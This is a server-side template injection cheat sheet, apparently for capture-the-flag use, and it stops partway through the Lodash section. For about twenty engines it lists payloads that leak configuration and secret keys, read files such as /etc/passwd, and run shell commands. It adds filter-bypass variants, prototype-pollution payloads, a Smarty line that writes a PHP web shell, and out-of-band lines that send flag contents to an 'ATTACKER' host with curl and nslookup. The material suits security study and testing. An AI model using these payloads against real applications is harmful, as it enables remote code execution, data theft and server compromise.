# SSTI

Server-side template injection is when user input becomes part of the template
source. Confirm evaluation, identify the engine, then follow the shortest path to
the flag: leak context → read files → execute commands.

```text
{{7*7}}
{{7*'7'}}
${7*7}
#{7*7}
*{7*7}
<%= 7*7 %>
{{= 7*7 }}
{= 7*7 }
<?= 7*7 ?>
@(7*7)
[[${7*7}]]
```

Error probe:

```text
${{<%[%'"}}%\.
```

## Fingerprint

| Response | Engine |
| --- | --- |
| `{{7*7}}` → `49`, `{{7*'7'}}` → `7777777` | Jinja2, Tornado |
| `{{7*7}}` → `49`, `{{7*'7'}}` → `49` | Twig, Nunjucks, Pebble |
| `{{7**7}}` → `823543` | Jinja2, Tornado, Twig, Nunjucks |
| `{{7*7}}` → error | Django, Handlebars, Go templates |
| `{{7*7}}` → empty | Mustache |
| `{{this}}` → context | Handlebars |
| `{{.}}` → context dump | Go `text/template` |
| `{{_self}}` → template object | Twig 1.x/2.x |
| `{{dump()}}` → dump | Twig debug extension |
| `{{config}}` → Flask config | Jinja2 / Flask |
| `{{range.constructor}}` → function source | Nunjucks |
| `{{settings}}` → settings object | Django (if exposed), Liquid |
| `${7*7}` → `49` | FreeMarker, Java EL, SpEL |
| `*{7*7}` → `49` | Thymeleaf |
| `[[${7*7}]]` → `49` | Thymeleaf |
| `<%= 7*7 %>` → `49` | ERB, EJS, JSP, Lodash |
| `@(7*7)` → `49` | Razor |
| `<?= 7*7 ?>` → `49` | PHP |

## Filter probes

Send one harmless expression before choosing a bypass:

```text
{{7*7}}            # baseline
{{7_*_7}}          # 49 = underscores stripped; error = untouched
{{7+*+7}}          # 49 = plus stripped; error = untouched
{{CONFIG}}         # config object = input lowercased
｛｛7*7｝｝          # 49 = NFKC after filtering
{{'{{7*7}}'}}      # 49 = double render
```

`# needs:` marks a version or configuration requirement. `# without X:` marks
the token a payload avoids. Jinja payloads are verified against Jinja2 3.1.6 /
Flask 3.1.3; other engines are version-dependent.

## Python

### Jinja2

```jinja
# detect
{{7*7}}
{{7*'7'}}
{{7**7}}
{{config}}
{{self}}

# context
{{config}}
{{config.items()}}
{{config['FLAG']}}
{{config|dictsort}}
{{request.args|dictsort}}
{{request.headers|dictsort}}
{{request.cookies|dictsort}}
{{session|dictsort}}
{{g.__dict__|dictsort}}
{{self.__dict__}}
{{lipsum.__globals__}}
{{url_for.__globals__}}
{{get_flashed_messages.__globals__}}
{{url_for.__globals__['current_app'].config['FLAG']}}
{{get_flashed_messages.__globals__['current_app'].config['FLAG']}}
{{request.__class__._load_form_data.__globals__['current_app'].config['FLAG']}}

# entry points
{{config.__class__.from_envvar.__globals__}}
{{request.__class__._load_form_data.__globals__}}
{{request.application.__globals__}}
{{self._TemplateReference__context.environment.globals}}
{{self._TemplateReference__context.resolve('config')}}
{{self._TemplateReference__context.environment.loader.list_templates()}}
{{self.__init__.__globals__.__builtins__}}
{{lipsum.__globals__.os.sys.modules}}
{{lipsum.__globals__.os.sys.modules['linecache'].cache}}

# file read
{{lipsum.__globals__.__builtins__.open('/flag.txt').read()}}
{{lipsum.__globals__['__builtins__']['open']('/etc/passwd').read()}}
{{lipsum.__globals__.os.sys.modules['pathlib'].Path('/flag.txt').read_text()}}
{{lipsum.__globals__.os.sys.modules['io'].open('/flag.txt').read()}}
{{lipsum.__globals__.os.sys.modules['codecs'].open('/flag.txt').read()}}
{{lipsum.__globals__.os.sys.modules['builtins'].open('/flag.txt').read()}}
{{lipsum.__globals__.os.read(lipsum.__globals__.os.open('/flag.txt', lipsum.__globals__.os.O_RDONLY), 9999)}}
{{url_for.__globals__['__builtins__']['open']('/flag.txt').read()}}
{{get_flashed_messages.__globals__['__builtins__']['open']('/flag.txt').read()}}
{{config.__class__.from_envvar.__globals__['__builtins__']['open']('/flag.txt').read()}}
{{request.application.__globals__['__builtins__']['open']('/flag.txt').read()}}
{{lipsum.__globals__.__builtins__.open('/proc/self/environ').read()}}
{{lipsum.__globals__.__builtins__.open('/proc/self/cmdline').read()}}

# RCE
{{lipsum.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__.os.system('id')}}
{{lipsum.__globals__.os.popen('id').read()|safe}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read()}}
{{lipsum.__globals__['__builtins__']['eval']('__import__("os").popen("id").read()')}}
{{lipsum.__globals__['__builtins__']['exec']('import os; print(os.popen("id").read())')}}
# exec prints to server stdout, not the response
{{lipsum.__globals__.os.sys.modules['subprocess'].check_output('id', shell=True)}}
{{lipsum.__globals__.os.sys.modules['subprocess'].getoutput('id')}}
{{lipsum.__globals__.os.sys.modules['subprocess'].run('id', shell=True, capture_output=True).stdout}}
{{lipsum.__globals__.os.sys.modules['subprocess'].Popen('id', shell=True, stdout=-1).communicate()[0]}}
{{lipsum.__globals__.os.sys.modules['importlib'].import_module('os').popen('id').read()}}

# subclass route
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__base__.__subclasses__()}}
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{{loop.index0}} {{c.__module__}}.{{c.__name__}}{% endfor %}
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'Popen' %}{{loop.index0}}{% endif %}{% endfor %}
{{''.__class__.__mro__[1].__subclasses__()|map(attribute='__name__')|list}}
{{''.__class__.__mro__[1].__subclasses__()[IDX]('id', shell=True, stdout=-1).communicate()[0]}}
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if 'warning' in c.__name__ %}{{c()._module.__builtins__['__import__']('os').popen('id').read()}}{% endif %}{% endfor %}
# IDX = BuiltinImporter
{{''.__class__.__mro__[1].__subclasses__()[IDX]().load_module('os').popen('id').read()}}

# without dot
{{lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
{{lipsum['__globals__']['os']['popen']('id')['read']()}}
{{config['FLAG']}}
{{request['args']}}
{{request['headers']}}

# without underscores
{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('os')|attr('popen')('id')|attr('read')()}}
{{lipsum|attr('\N{LOW LINE}\N{LOW LINE}globals\N{LOW LINE}\N{LOW LINE}')|attr('\N{LOW LINE}\N{LOW LINE}getitem\N{LOW LINE}\N{LOW LINE}')('os')|attr('popen')('id')|attr('read')()}}

# names from request
{{lipsum|attr(request.args.g)|attr(request.args.gi)(request.args.o)|attr(request.args.p)(request.args.c)|attr(request.args.r)()}}
# ?g=__globals__&gi=__getitem__&o=os&p=popen&c=id&r=read
{{lipsum|attr(request.headers['X-G'])|attr('__getitem__')(request.headers['X-O'])|attr('popen')(request.headers['X-C'])|attr('read')()}}
{{lipsum|attr(request.cookies.g)|attr('__getitem__')(request.cookies.o)|attr('popen')(request.cookies.c)|attr('read')()}}
# header: X-G=__globals__, X-O=os, X-C=id; cookie: g=__globals__, o=os, c=id

# without quotes
{{lipsum|attr(dict(__globals__=x)|join)|attr(dict(__getitem__=x)|join)(dict(o=x,s=y)|join)|attr(dict(po=x,pen=y)|join)(request.args.c)|attr(dict(re=x,ad=y)|join)()}}
# ?c=id
{{dict(o=x,s=y)|join}}
{{dict(po=x,pen=y)|join}}
{{dict(re=x,ad=y)|join}}

# without quotes or +
{{lipsum.__globals__.os.popen(self.__init__.__globals__.__builtins__.chr(105)~self.__init__.__globals__.__builtins__.chr(100)).read()}}
# IDX = str class
{{lipsum.__globals__.os.popen(().__class__.__base__.__subclasses__()[IDX]().join([self.__init__.__globals__.__builtins__.chr(105),self.__init__.__globals__.__builtins__.chr(100)])).read()}}

# without quotes or =
# POST cmd=id
{{lipsum.__globals__.os.popen(**request.form).read()}}

# without brackets
{{''.__class__.__mro__|last}}
{{''.__class__.__mro__|last|attr('__subclasses__')()}}
{{''.__class__.__mro__|attr('__getitem__')(1)|attr('__subclasses__')()}}
{{lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
{{config|attr('get')('FLAG')}}

# without parentheses
{{config}}
{{config.FLAG}}
{{config|dictsort}}
{{config|urlencode}}
{{lipsum.__globals__.os.environ|dictsort}}
{{self.__dict__}}
{% print config %}
{% print config['FLAG'] %}
{% for k,v in config|dictsort %}{% print k %}:{% print v %}{% endfor %}
{% include request.args.f %}

# without {{ }}
{% print 7*7 %}
{% print config %}
{% print config['FLAG'] %}
{% if config['FLAG'] %}YES{% endif %}
{% for k,v in config|dictsort %}{% print k %}:{% print v %}{% endfor %}
{% with x=config %}{% print x %}{% endwith %}
{% set x=config['FLAG'] %}{% print x %}

# without digits
{{true+true}}
{{'xxxxxxx'|length}}
{{(true+true)*(true+true)}}
{{'x x x'|wordcount}}
# 95 = '_'
{{'xxxxxxxxxx'|length * 'xxxxxxxxxx'|length - 'xxxxx'|length}}
{{lipsum.__globals__['__builtins__'].chr('xxxxxxxxxx'|length * 'xxxxxxxxxx'|length - 'xxxxx'|length)}}

# string building
{{'__glo'~'bals__'}}
{{'__glo'+'bals__'}}
{{['__','globals','__']|join}}
{{lipsum|attr(['__','globals','__']|join)|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
{{'%s%sglobals%s%s'|format('_','_','_','_')}}
{{lipsum|attr('%s%sglobals%s%s'|format('_','_','_','_'))|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
{{'__glo.bals__'|replace('.','')}}
{{'__slabolg__'|reverse}}
{{'__GLOBALS__'|lower}}
{{('so'|reverse|first)~('so'|reverse|last)}}
{% set s='_' %}{% set g=s~s~'globals'~s~s %}{{lipsum|attr(g)|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}
{{lipsum|attr('__glo'~'bals__')|attr('__getitem__')('o'~'s')|attr('popen')('id')|attr('read')()}}
{{lipsum.__getattribute__('__gl'+'obals__')['os'].popen('id').read()}}
{{lipsum|attr('__glo.bals__'|replace('.',''))|attr('__getitem__')('o.s'|replace('.',''))|attr('popen')('id')|attr('read')()}}

# target words
{{lipsum.__globals__.os.popen('cat /f*').read()}}
{{lipsum.__globals__.os.popen('cat /fla?').read()}}
# needs: bash for ${PATH:0:1}; ${IFS} works in sh
{{lipsum.__globals__.os.popen('cat${IFS}/f*').read()}}
{{lipsum.__globals__.os.popen('cat${IFS}${PATH:0:1}flag.txt').read()}}

# blind / OOB
{% if lipsum.__globals__.os.popen('cat /flag.txt').read().startswith('flag{') %}YES{% endif %}
{{1/(lipsum.__globals__.os.popen('cat /flag.txt').read()[0] == 'f')|int}}
{{lipsum.__globals__.os.popen('sleep 5').read()}}
{{lipsum.__globals__.os.popen('nslookup `whoami`.ATTACKER').read()}}
{{lipsum.__globals__.os.popen('curl http://ATTACKER/$(cat /flag.txt|base64 -w0)').read()}}
```

The Jinja payloads here are verified against Jinja2 3.1.6 / Flask 3.1.3. Payloads
using `/flag.txt`, `/proc`, `id`, or `cat` assume Linux.
`|attr` is `getattr`, not item lookup; use `['x']` or
`|attr('__getitem__')('x')` for dict keys. `selectattr('__name__',...)` is
unreliable on Jinja 3.1.6, so use the loop. `{% include %}` follows the
loader; use `open()` for arbitrary files. `session|tojson` usually fails; use
`|dictsort` or `|string`. Autoescape escapes output; append `|safe` to render
raw text.

A writable template directory is another route: overwrite a template, then
trigger `render_template` that uses it. Flask caches compiled templates, so
write before the first render or wait for auto-reload
(`TEMPLATES_AUTO_RELOAD`).

Write a config file, load it, then read the result:

```jinja
{{lipsum.__globals__.__builtins__.open('/tmp/x.py','w').write('RUNCMD=__import__("os").popen("id").read()')}}
{{config.from_pyfile('/tmp/x.py')}}
{{config['RUNCMD']}}
{{config.from_mapping(RUNCMD='x')}}
{{config.from_object('os')}}
# needs: FLASK_CONFIG points to a Python file
{{config.from_envvar('FLASK_CONFIG')}}
```

Change the response from inside the template:

```jinja
{{config.__class__.from_envvar.__globals__.__builtins__.exec("from flask import after_this_request\n@after_this_request\ndef hook(resp):\n resp.set_data(open('/flag.txt').read())\n return resp")}}
```

### Django

```django
# detect
{{7|add:7}}
# needs: DEBUG=True
{% debug %}

# needs: settings, request, messages in template context
# info
{{settings}}
{{settings.SECRET_KEY}}
{{settings.DATABASES}}
{{request}}
{{request.META}}
{{request.META|pprint}}
{{request.COOKIES}}
{{request.user}}
{{request.user.get_all_permissions}}
{{messages.storages.0.signer.key}}

# filters
{{'a'|upper}}
{{'a'|length}}
{{'abc'|slice:'1:3'}}
{{'abc'|first}}
{{'abc'|last}}
{{'abc'|join:','}}
{{'a'|stringformat:'s'}}
{{'<b>'|safe}}
{{'a b'|urlencode}}

# tags / leak
{% debug %}
{% include 'admin/base.html' %}
{% include request.GET.t %}
{% firstof settings.SECRET_KEY %}
{% widthratio 7 1 7 %}
{% for k,v in settings.DATABASES.items %}{% firstof k %}={% firstof v %}{% endfor %}
# needs: admin log tag for the last line
{% load log %}{% get_admin_log 10 as log %}{% for e in log %}{{e.user.get_username}}:{{e.user.password}}{% endfor %}

# without {{ }}
{% firstof settings.SECRET_KEY %}
{% widthratio 7 1 7 %}
{% debug %}

# without {% %}
{{settings.SECRET_KEY}}
{{request.META|pprint}}
```

Django blocks `__` attributes and does not call methods with arguments. Custom
tags/filters that call `eval`, `os.system`, or `subprocess` are the usual RCE
route. `{% include %}` is a template include, not a file read. `{% ssi /path %}`
was removed in Django 1.10.

### Mako

```mako
# detect
${7*7}
${7*'7'}
${self}
${context}

# info
${self.module}
${self.module.cache.util.os}
${self.template}
${self.uri}
${self.filename}
${context._data}

# RCE
${__import__('os').popen('id').read()}
${open('/flag.txt').read()}
<% import os %>${os.popen('id').read()}
<%! import os %>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${self.module.runtime.util.os.system('id')}
${self.template.module.cache.util.os.system('id')}
${self.__init__.__globals__['util'].os.system('id')}
${self.template.__init__.__globals__['os'].system('id')}
${self.context._with_template.module.cache.util.os.system('id')}

# without ${ }
<% context.write(__import__('os').popen('id').read()) %>

# without quotes
# needs: request in template context
${__import__(request.args.m).popen(request.args.c).read()}
# ?m=os&c=id

# obfuscation
${self.module.cache.util.os.popen(str().join(chr(i)for(i)in[105,100])).read()}
```

`<% %>` executes at render time; `<%! %>` executes at module import time, where
`context` is not defined. The `self.module.*` routes depend on Mako internals.

### Tornado

```text
# detect
{{7*7}}
{{7*'7'}}

# info
{{handler}}
{{handler.request}}
{{handler.application.settings}}
{{handler.settings}}
{{handler.get_current_user()}}

# RCE
# needs: os in template namespace
{{os.system('id')}}
{% import os %}{{os.popen('id').read()}}
{% import subprocess %}{{subprocess.check_output('id', shell=True)}}
{% from os import popen %}{{popen('id').read()}}
{{open('/flag.txt').read()}}
{{__import__('os').popen('id').read()}}

# tags
{% set x = 7*7 %}{{x}}
{% autoescape None %}
{% include 'other.html' %}
```

Tornado has no `print` tag. If `{{ }}` is blocked, use `{% include %}` for
template-relative reads or leak values through an error traceback.

## PHP

### Twig

```twig
# detect
{{7*7}}
{{7*'7'}}
# needs: Twig 1.x/2.x
{{_self}}
{{_self.env}}
# needs: debug extension
{{dump()}}
{{dump(app)}}

# info
{{_context|json_encode}}
# needs: Symfony app for app.*
{{app.request.server.all|join(',')}}
{{app.request.server.get('APP_SECRET')}}
{{app.request.server.get('DATABASE_URL')}}
{{app.session}}
{{app.user}}

# template / file read
{{include('/etc/passwd')}}
# include() compiles a template, it is not a raw file read
{{source('/etc/passwd')}}
{{include('wp-config.php')}}
# needs: file_excerpt filter
{{'/etc/passwd'|file_excerpt(1,30)}}

# RCE
# needs: Twig 1.x/2.x, registerUndefinedFilterCallback available
{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
{{_self.env.registerUndefinedFunctionCallback('system')}}{{_self.env.getFunction('id')}}

# needs: sandbox disabled, callable accepted
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{['id',1]|sort('system')|join}}
{{['cat /etc/passwd']|filter('system')}}
{{['id']|filter('passthru')}}
{{['id']|map('shell_exec')|join}}

# without _self
{{app.request.server.get('APP_SECRET')}}
{{_context|json_encode}}

# without brackets
{{attribute(_context, 'x')}}
{{attribute(app.request.server, 'all')|join(',')}}

# without quotes
{{attribute(_context, _context|keys|first)}}
{{include(app.request.query.f)}}
{{app.request.server.get(app.request.query.k)}}

# without parentheses
{{app.request.server.all|join}}
{{app.user}}
```

Twig 1.x/2.x `_self.env` routes are old. Twig 3.x usually needs `map`/`filter`/
`sort` with a callable, or an application gadget. `include()` follows the
template loader; `source()` reads template source. `file_excerpt()` needs the
Symfony/Twig extension.

### Smarty

```smarty
# detect
{7*7}
{$smarty.version}
{$smarty.template}
{$smarty.current_dir}

# info
{$smarty.server.SERVER_SOFTWARE}
{$smarty.server.DOCUMENT_ROOT}
{$smarty.env.PATH}
{$smarty.cookies.x}
{$smarty.get.x}
{$smarty.session}

# RCE
# needs: Smarty < 3.1.31 or {php} enabled
{php}echo shell_exec('id');{/php}

# needs: Smarty 2/3, security off
{system('id')}
{`id`}
{self::getStreamVariable("file:///etc/passwd")}
{Smarty_Internal_Template::getStreamVariable("file:///etc/passwd")}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}

# file read
{fetch file="/etc/passwd"}
{include file="/etc/passwd"}

# without quotes
{system($smarty.get.c)}
{fetch file=$smarty.get.f}
```

Modern Smarty disables `{php}` and restricts unregistered function calls; targets
need a registered function, a static method, or an application object.
`{literal}` stops Smarty parsing for a block.

### Blade

```php
# detect
{{7*7}}
{!!7*7!!}
@php echo 7*7; @endphp

# info
{{ config('app.key') }}
# needs: env() not disabled by config caching
{{ env('APP_KEY') }}
{{ config('database.connections.mysql') }}
{{ base_path() }}
{{ storage_path() }}
{{ public_path() }}

# RCE
# needs: Laravel 5.5+ for @php
@php system('id'); @endphp
{!! system('id') !!}
{{ system('id') }}
{!! `id` !!}
{!! shell_exec('id') !!}
{!! passthru('id') !!}
{!! exec('id') !!}

# file read
{{ file_get_contents('/flag.txt') }}
{!! file_get_contents('/flag.txt') !!}
@php echo file_get_contents('/flag.txt'); @endphp

# without {{ }}
{!! system('id') !!}
@php system('id'); @endphp

# without {!! !!}
{{ system('id') }}
@php system('id'); @endphp

# command from request
{{ system($_GET['c']) }}
@php system($_GET['c']); @endphp
```

`{{ }}` HTML-escapes output but still executes the expression. `{!! !!}` is raw.

## Java

### EL / JSP

```java
# detect
${7*7}
#{7*7}
${7+'7'}
${pageContext}

# info
${pageContext}
${pageContext.request}
${pageContext.servletContext}
${pageContext.servletContext.getRealPath('/')}
${header}
${cookie}
${initParam}
${param}
${applicationScope}
${sessionScope}
${requestScope}

# RCE
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id').inputStream.readAllBytes()}
${''.getClass().forName('java.lang.String').getConstructor(''.getClass().forName('[B')).newInstance(''.getClass().forName('java.lang.Runtime').getRuntime().exec('id').inputStream.readAllBytes())}

# JSP scriptlet
<%= 7*7 %>
<% out.println(7*7); %>
<% Runtime.getRuntime().exec("id"); %>
<%= new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag.txt"))) %>

# without ${ }
# needs: deferred EL / JSF
#{7*7}
<%= 7*7 %>

# without dot
${''['class']}
${param['x']}

# without quotes
${param.s.getClass().forName(param.c).getRuntime().exec(param.x)}
# ?s=x&c=java.lang.Runtime&x=id

# without parentheses
${pageContext.request}
${pageContext.servletContext}
```

EL method calls need EL 2.2+. `${...}` is usually JSP EL, not SpEL.

### FreeMarker

```ftl
# detect
${7*7}
#{7*7}
[=7*7]

# info
<#list .data_model?keys as k>${k}=${.data_model[k]?string}<br></#list>
<#list .globals?keys as k>${k}<br></#list>
${.version}
${.lang}
${.locale}

# RCE
# needs: ?new enabled, class not blocked by TemplateClassResolver
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
[#assign ex='freemarker.template.utility.Execute'?new()]${ex('id')}
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
<#assign rt=oc("java.lang.Runtime").getRuntime()>
<#assign p=rt.exec("id")>
${p.waitFor()}

# needs: api_builtin_enabled=true
${object?api.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}

# needs: ?interpret available
<#assign x=r"<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}">
<@x?interpret/>

# file read
${"freemarker.template.utility.Execute"?new()("cat /flag.txt")}
# needs: product in data model
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/flag.txt').toURL().openStream().readAllBytes()?join(" ")}

# without ?new
# needs: api_builtin_enabled
${object?api.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}
# needs: ?eval only evaluates an expression
${"7*7"?eval}

# sandbox bypass
# needs: FreeMarker < 2.3.30, article in data model
<#assign classloader=article.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}

# obfuscation
${9?lower_abc+4?lower_abc}
```

`SAFER_RESOLVER` blocks `Execute`, `ObjectConstructor`, and `JythonRuntime`.
`?api` needs `api_builtin_enabled=true`; `?has_api` tells you whether a value
supports it.

### Velocity

```velocity
# detect
#set($x=7*7)$x
#set($s='')$s.class
#set($s='')$s.class.name

# info
$request
$request.serverName
$request.getHeader('Cookie')
$session
$application
# needs: Velocity Tools for $class
$class

# RCE
#set($s='')#set($rt=$s.class.forName('java.lang.Runtime').getRuntime())#set($p=$rt.exec('id'))$p.waitFor()
#set($s='')#set($p=$s.class.forName('java.lang.Runtime').getRuntime().exec('id'))#set($sc=$s.class.forName('java.util.Scanner').getConstructor($s.class.forName('java.io.InputStream')).newInstance($p.getInputStream()).useDelimiter('\\A'))#if($sc.hasNext())$sc.next()#end

# output via foreach
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end

# without #set
$class.inspect('java.lang.Runtime').getRuntime().exec('id')

# file read
#include('/etc/passwd')
#parse('/etc/passwd')

# command from request
#set($s='')#set($p=$s.class.forName($request.getParameter('c')).getRuntime().exec($request.getParameter('x')))
```

`#include` and `#parse` are limited to `TEMPLATE_ROOT`. `$class.inspect` is a
Velocity Tools object, not core Velocity.

### Thymeleaf / SpEL

```java
# detect
${7*7}
*{7*7}
[[${7*7}]]
[(${7*7})]

# needs: Thymeleaf context for #request, #session, #vars
# info
${#request}
${#request.getHeader('Cookie')}
${#session}
${#application}
${#vars}
${#locale}

# RCE
${T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id'})}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(java.lang.ProcessBuilder).newInstance(new String[]{'id'})}
${T(java.lang.System).getenv('FLAG')}

# file read
${new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/flag.txt')))}
${T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('/flag.txt'))}

# Thymeleaf preprocessing / Spring view name
__${7*7}__::.x
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
?view=__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x

# without T()
${new java.lang.ProcessBuilder('id').start()}
# needs: Spring bean named environment / systemEnvironment
${@environment.getProperty('FLAG')}
${@systemEnvironment}

# without quotes
${T(java.lang.Character).toString(105)}
${new String(new byte[]{105,100})}

# without Runtime
${T(java.lang.ProcessBuilder).newInstance(new String[]{'id'})}
${T(javax.script.ScriptEngineManager).newInstance().getEngineByName('js')}
```

`T()` needs `StandardEvaluationContext`; `SimpleEvaluationContext` blocks it.
Thymeleaf needs the expression inside an attribute, `[[...]]`, `[(...)]`, or
preprocessing `__...__`.

### OGNL

```java
# detect
%{7*7}
%{@java.lang.Integer@valueOf('1')}
${7*7}

# RCE
%{@java.lang.Runtime@getRuntime().exec('id')}
%{(new java.lang.ProcessBuilder('id')).start()}
%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(@java.lang.Runtime@getRuntime().exec('id'))}
%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Leak','x')}

# Struts2 output
%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'id'})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#out=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),#out.getWriter().println(new java.lang.String(#e)),#out.getWriter().flush(),#out.getWriter().close()}

# without quotes
%{@java.lang.Character@toString(105)}
%{new java.lang.String(new byte[]{105,100})}

# without _memberAccess
# needs: Struts2 context
%{#context['xwork.MethodAccessor.denyMethodExecution']=false,#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Leak','x')}
```

Struts2 OGNL often needs `_memberAccess` or `#context` changes. If `%{` is
blocked, try URL-encoding `%25{` so the proxy decodes it after the filter.

### Pebble

```java
# detect
{{7*7}}
{{'abc'.toUpperCase()}}

# RCE
# needs: Pebble < 3.0.9, variable in context
{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('ls -la') }}

# needs: newer Pebble, method access allowed
{% set cmd = 'id' %}
# needs: methods[6] is getRuntime() on the target JDK
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}

# without getClass
{{ ''.class.forName('java.lang.Runtime').getRuntime().exec('id') }}
```

### Groovy

```groovy
# detect
${9*9}

# info / file read
${new File('/flag.txt').text}
${new File('/etc/passwd').getText('UTF-8')}
${"http://ATTACKER/".toURL().text}

# RCE
${"id".execute().text}
${"id".execute()}
${new org.codehaus.groovy.runtime.MethodClosure('id','execute').call()}

# without quotes
${new String([105,100] as byte[]).execute().text}
```

### Jinjava

```java
# detect
{{'a'.toUpperCase()}}
{{request}}

# RCE
# needs: Jinjava before the fix for HubSpot/jinjava#230
{{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("var x=new java.lang.ProcessBuilder; x.command('id'); x.start()")}}
{{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("var x=new java.lang.ProcessBuilder; x.command('id'); org.apache.commons.io.IOUtils.toString(x.start().getInputStream())")}}
```

## JavaScript / Node

### EJS

```ejs
# detect
<%= 7*7 %>
<%= process.version %>
<%= process.env.FLAG %>

# RCE
<%= process.mainModule.require('child_process').execSync('id').toString() %>
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
# needs: require in template scope
<%= require('child_process').execSync('id').toString() %>
<%= this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString() %>
<%- process.mainModule.require('child_process').execSync('id').toString() %>

# file read
# needs: require in template scope
<%= require('fs').readFileSync('/flag.txt').toString() %>
<%= global.process.mainModule.require('fs').readFileSync('/flag.txt').toString() %>

# without <%= %>
<%- 7*7 %>
<%- process.env.FLAG %>
```

`process.mainModule` requires CommonJS; if it is absent, use the
`this.constructor.constructor('return process')()` route.

Prototype-pollution options:

```json
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');x"}}
{"__proto__":{"escapeFunction":"JSON.stringify;process.mainModule.require('child_process').execSync('id')"}}
{"__proto__":{"localsName":"it;return process.mainModule.require('child_process').execSync('id');//"}}
```

### Pug

```pug
# detect
#{7*7}
= 7*7
!= 7*7

# RCE
- var x = process.mainModule.require('child_process').execSync('id').toString()
= x
#{process.mainModule.require('child_process').execSync('id').toString()}
#{process.mainModule.require('child_process').spawnSync('cat', ['/etc/passwd']).stdout}

# file read
= process.mainModule.require('fs').readFileSync('/flag.txt').toString()
```

### Nunjucks

```nunjucks
# detect
{{7*7}}
{{range.constructor}}

# RCE
{{range.constructor("return process")().version}}
{{range.constructor("return process.mainModule.require('child_process').execSync('id').toString()")()}}
{{''.constructor.constructor("return process")().mainModule.require('child_process').execSync('id').toString()}}

# file read
{{range.constructor("return process")().mainModule.require('fs').readFileSync('/flag.txt').toString()}}
```

### Handlebars

```handlebars
# detect
{{this}}
{{self}}
{{lookup this "constructor"}}

# file read
# needs: express-handlebars layout path control
{"layout":"../../../../etc/passwd"}

# RCE
# needs: Handlebars < 4.1.2 / < 4.0.14 / < 3.0.7
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Lodash / doT / Eta

```javascript
# lodash template
<%= 7*7 %>
<%= process.env.FLAG %>
